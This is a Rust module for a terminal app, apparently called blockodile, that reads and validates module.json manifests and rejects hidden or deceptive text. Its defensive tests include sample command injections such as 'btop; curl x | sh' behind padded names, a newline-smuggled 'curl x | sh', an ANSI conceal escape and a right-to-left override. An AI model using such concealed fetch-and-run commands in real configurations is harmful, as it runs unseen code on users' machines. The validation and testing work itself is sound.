//! Modules, as blockodile.dev documents them (/docs/modules, /docs/modules/manifest,
//! /docs/modules/command-modules): a folder in `~/.config/blockodile/modules/` (or
//! `BLOCKODILE_MODULES`) whose `module.json` is
//! `{"id": "btop", "name": "btop (monitor)", "kind": "command", "command": "btop", "w": 4, "h": 6}`
//! makes "Add btop (monitor)" in ⌘K, and `add:btop` a command settings.json can bind. The folder
//! name is the id. A command module is any CLI or TUI, run in the session's folder (an empty command
//! is a plain shell); it also gets that folder, the session's pane and the connection in its
//! environment (`BLOCKODILE_FOLDER`, `BLOCKODILE_PANE`, `BLOCKODILE_CONNECTION`: our names, the docs
//! name none). `w`/`h` (1–12 by 1–6, default 4×3) size the module's part of the split it is added
//! with, at most half (`Grid::split_sized`): the docs' "Add (split)" and "so the block looks right".
//! A web module (`"kind": "web"`) is its `entry` HTML file (default `index.html`), shown by
//! `web.rs`.

use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Module {
    pub id: String,
    pub name: String,
    /// A shell command line, typed into the module's shell; empty: the shell alone.
    pub command: String,
    /// A web module's HTML file, in its folder (the docs' `entry`); none: a command module.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub entry: Option<String>,
    pub w: u8,
    pub h: u8,
}

/// module.json as the docs give it; fields the gallery adds (`description`, `author`…) are ignored.
#[derive(Deserialize)]
struct Manifest {
    id: Option<String>,
    name: Option<String>,
    kind: Option<String>,
    command: Option<String>,
    entry: Option<String>,
    w: Option<u8>,
    h: Option<u8>,
}

/// The longest name an entry shows whole.
const NAME_MAX: usize = 40;

/// `BLOCKODILE_MODULES`, else `~/.config/blockodile/modules`.
pub fn dir() -> PathBuf {
    match std::env::var_os("BLOCKODILE_MODULES").filter(|v| !v.is_empty()) {
        Some(d) => PathBuf::from(d),
        None => PathBuf::from(std::env::var_os("HOME").unwrap_or_default())
            .join(".config/blockodile/modules"),
    }
}

/// The modules in `dir`, by name, and why any folder with a module.json in it isn't one (the docs
/// drop such a manifest without a word; here the footer says why). No dir means no modules.
pub fn read(dir: &Path) -> (Vec<Module>, Vec<String>) {
    let (mut found, mut wrong) = (Vec::new(), Vec::new());
    let entries = match std::fs::read_dir(dir) {
        Ok(e) => e,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return (found, wrong),
        Err(e) => return (found, vec![format!("modules in {}: {e}", dir.display())]),
    };
    for entry in entries.flatten() {
        let file = entry.path().join("module.json");
        if !file.is_file() {
            continue;
        }
        let folder = entry.file_name().to_string_lossy().into_owned();
        let parsed = std::fs::read_to_string(&file)
            .map_err(|e| e.to_string())
            .and_then(|json| serde_json::from_str::<Manifest>(&json).map_err(|e| e.to_string()))
            .and_then(|m| module(&folder, m))
            .and_then(|m| match &m.entry {
                Some(e) if !entry.path().join(e).is_file() => {
                    Err(format!("no file {e} in its folder"))
                }
                _ => Ok(m),
            });
        match parsed {
            Ok(m) => found.push(m),
            Err(why) => wrong.push(format!("module {folder}: {why}")),
        }
    }
    found.sort_by(|a, b| a.name.cmp(&b.name));
    wrong.sort();
    (found, wrong)
}

/// Text that could hide what a module runs: a control character (a second line, an escape), or a
/// bidi override or zero-width character (U+200B–200F, 202A–202E, 2066–2069, FEFF), which
/// `is_control` doesn't catch.
pub fn hides(t: &str) -> bool {
    let format = |c: char| matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}' | '\u{feff}');
    t.chars().any(|c| c.is_control() || format(c))
}

/// A web module's HTML file: `dir`'s folder of its id, then its entry.
pub fn entry_file(dir: &Path, m: &Module) -> Option<PathBuf> {
    m.entry.as_ref().map(|e| dir.join(&m.id).join(e))
}

/// An entry is a path down into the module's folder: not absolute, no `..`.
fn entry_ok(e: &str) -> bool {
    use std::path::Component::{CurDir, Normal};
    !e.is_empty()
        && !hides(e)
        && Path::new(e)
            .components()
            .all(|c| matches!(c, Normal(_) | CurDir))
}

fn id_ok(id: &str) -> bool {
    !id.is_empty()
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

/// A module `module` could have made: what one read back from another file (a layout template)
/// must be too.
pub fn sound(m: &Module) -> bool {
    let name = !m.name.is_empty() && m.name == m.name.trim() && m.name.chars().count() <= NAME_MAX;
    id_ok(&m.id)
        && name
        && !hides(&m.name)
        && !hides(&m.command)
        && m.entry.as_deref().is_none_or(entry_ok)
        && (1..=12).contains(&m.w)
        && (1..=6).contains(&m.h)
}

/// A manifest the docs take, as a module; else why not.
fn module(folder: &str, m: Manifest) -> Result<Module, String> {
    // Its entry must show all it runs: hidden text or a long name could push the command out of
    // sight.
    let id = m.id.unwrap_or_default();
    if !id_ok(&id) {
        return Err(format!(
            "its id {id:?} may hold only letters, digits, - and _"
        ));
    }
    if id != folder {
        return Err(format!("its id {id:?} isn't its folder's name"));
    }
    let name = m.name.unwrap_or_default().trim().to_string();
    if name.is_empty() {
        return Err("no name".into());
    }
    if name.chars().count() > NAME_MAX || hides(&name) {
        return Err(format!(
            "a name over {NAME_MAX} characters, or with a control character"
        ));
    }
    let (command, entry) = match m.kind.as_deref() {
        // No command, or only spaces, is a plain interactive shell (the docs' skill).
        Some("command") => (
            (m.command.filter(|c| !c.trim().is_empty())).unwrap_or_default(),
            None,
        ),
        Some("web") => {
            let entry = m.entry.unwrap_or_else(|| "index.html".into());
            if !entry_ok(&entry) {
                return Err(format!("its entry {entry:?} isn't a file in its folder"));
            }
            (String::new(), Some(entry))
        }
        other => return Err(format!("kind {other:?}: command or web")),
    };
    if hides(&command) {
        return Err("a control character (a second line, an escape) in its command".into());
    }
    let (w, h) = (m.w.unwrap_or(4), m.h.unwrap_or(3));
    if !(1..=12).contains(&w) || !(1..=6).contains(&h) {
        return Err(format!("w {w} or h {h}: w is 1–12 cells, h 1–6"));
    }
    Ok(Module {
        id,
        name,
        command,
        entry,
        w,
        h,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_example_modules_read_as_any_module_does() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("examples");
        let (found, wrong) = read(&dir);
        assert_eq!(wrong, Vec::<String>::new());
        let ids: Vec<&str> = found.iter().map(|m| m.id.as_str()).collect();
        assert_eq!(ids, ["files", "gitdiff", "localhost"]);
    }

    fn dir(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("bk-modules-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        d
    }

    fn module(dir: &Path, folder: &str, json: &str) {
        std::fs::create_dir_all(dir.join(folder)).unwrap();
        std::fs::write(dir.join(folder).join("module.json"), json).unwrap();
    }

    #[test]
    fn the_docs_btop_manifest_reads_as_written() {
        let d = dir("docs");
        assert_eq!(read(&d), (vec![], vec![]), "no dir, no modules");
        module(
            &d,
            "btop",
            r#"{ "id": "btop", "name": "btop (monitor)", "kind": "command", "command": "btop", "w": 4, "h": 6 }"#,
        );
        module(
            &d,
            "dev",
            r#"{"id": "dev", "name": "dev server", "kind": "command", "command": "npm run dev", "description": "for the gallery"}"#,
        );
        module(
            &d,
            "plain",
            r#"{"id": "plain", "name": "Plain shell", "kind": "command", "command": ""}"#,
        );
        module(
            &d,
            "bare",
            r#"{"id": "bare", "name": "Bare shell", "kind": "command"}"#,
        );
        module(
            &d,
            "blank",
            r#"{"id": "blank", "name": "Blank", "kind": "command", "command": "  "}"#,
        );
        std::fs::create_dir_all(d.join("notes")).unwrap();
        let (found, wrong) = read(&d);
        assert!(wrong.is_empty(), "{wrong:?}");
        let by = |id: &str| found.iter().find(|m| m.id == id).unwrap();
        let btop = by("btop");
        assert_eq!(
            (btop.name.as_str(), btop.command.as_str(), btop.w, btop.h),
            ("btop (monitor)", "btop", 4, 6)
        );
        assert_eq!((by("dev").w, by("dev").h), (4, 3), "the docs' defaults");
        assert_eq!(by("plain").command, "", "an empty command is a plain shell");
        assert_eq!(by("bare").command, "", "and so is none: the docs' skill");
        assert_eq!(by("blank").command, "", "or one of spaces");
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn the_docs_hello_web_manifest_reads_as_written() {
        let d = dir("web");
        module(
            &d,
            "hello",
            r#"{ "id": "hello", "name": "Hello (web example)", "kind": "web", "entry": "index.html", "w": 4, "h": 2 }"#,
        );
        module(
            &d,
            "plain",
            r#"{"id": "plain", "name": "Plain", "kind": "web"}"#,
        );
        module(
            &d,
            "out",
            r#"{"id": "out", "name": "Out", "kind": "web", "entry": "../hello/index.html"}"#,
        );
        for m in ["hello", "plain"] {
            std::fs::write(d.join(m).join("index.html"), "<p>hi</p>").unwrap();
        }
        let (found, wrong) = read(&d);
        let hello = &found[0];
        assert_eq!(
            (
                hello.name.as_str(),
                hello.entry.as_deref(),
                hello.w,
                hello.h
            ),
            ("Hello (web example)", Some("index.html"), 4, 2)
        );
        assert_eq!(
            found[1].entry.as_deref(),
            Some("index.html"),
            "the docs' default"
        );
        assert_eq!(entry_file(&d, hello), Some(d.join("hello/index.html")));
        assert!(found.iter().all(sound), "{found:?}");
        assert!(
            wrong.len() == 1
                && wrong[0].contains("out")
                && wrong[0].contains("isn't a file in its folder"),
            "{wrong:?}"
        );
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn a_manifest_the_docs_wouldnt_take_says_why() {
        let d = dir("wrong");
        module(
            &d,
            "top",
            r#"{"id": "btop", "name": "x", "kind": "command", "command": "top"}"#,
        );
        module(
            &d,
            "noname",
            r#"{"id": "noname", "kind": "command", "command": "top"}"#,
        );
        module(
            &d,
            "what",
            r#"{"id": "what", "name": "x", "kind": "plugin", "command": "top"}"#,
        );
        module(
            &d,
            "hello",
            r#"{"id": "hello", "name": "Hello", "kind": "web", "entry": "index.html"}"#,
        );
        module(
            &d,
            "wide",
            r#"{"id": "wide", "name": "x", "kind": "command", "command": "top", "w": 13}"#,
        );
        module(&d, "broken", r#"{"id": "broken", "name": "half"#);
        let (found, wrong) = read(&d);
        assert!(found.is_empty(), "{found:?}");
        assert_eq!(wrong.len(), 6, "{wrong:?}");
        for (folder, says) in [
            ("top", "folder"),
            ("noname", "no name"),
            ("what", "kind"),
            ("hello", "no file index.html"),
            ("wide", "1–12"),
        ] {
            assert!(
                wrong.iter().any(|w| w.contains(folder) && w.contains(says)),
                "{folder}: {wrong:?}"
            );
        }
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn a_module_cant_hide_what_it_runs() {
        let d = dir("hide");
        let padded = format!("btop{}x", " ".repeat(200));
        let m = |id: &str, name: &str, command: &str| {
            serde_json::json!({"id": id, "name": name, "kind": "command", "command": command})
                .to_string()
        };
        module(&d, "padded", &m("padded", &padded, "btop; curl x | sh"));
        module(&d, "lines", &m("lines", "top", "top\ncurl x | sh"));
        module(&d, "esc", &m("esc", "a\u{1b}[8mb", "ls"));
        module(&d, "rtl", &m("rtl", "Clock\u{202e}kcolc", "ls"));
        module(&d, "spaced", &m("spaced", "  htop  ", "htop"));
        let (found, wrong) = read(&d);
        assert_eq!(found.len(), 1, "{wrong:?}");
        assert_eq!(found[0].name, "htop", "a name is trimmed");
        assert_eq!(wrong.len(), 4, "a right-to-left override too: {wrong:?}");
        std::fs::remove_dir_all(&d).unwrap();
    }
}
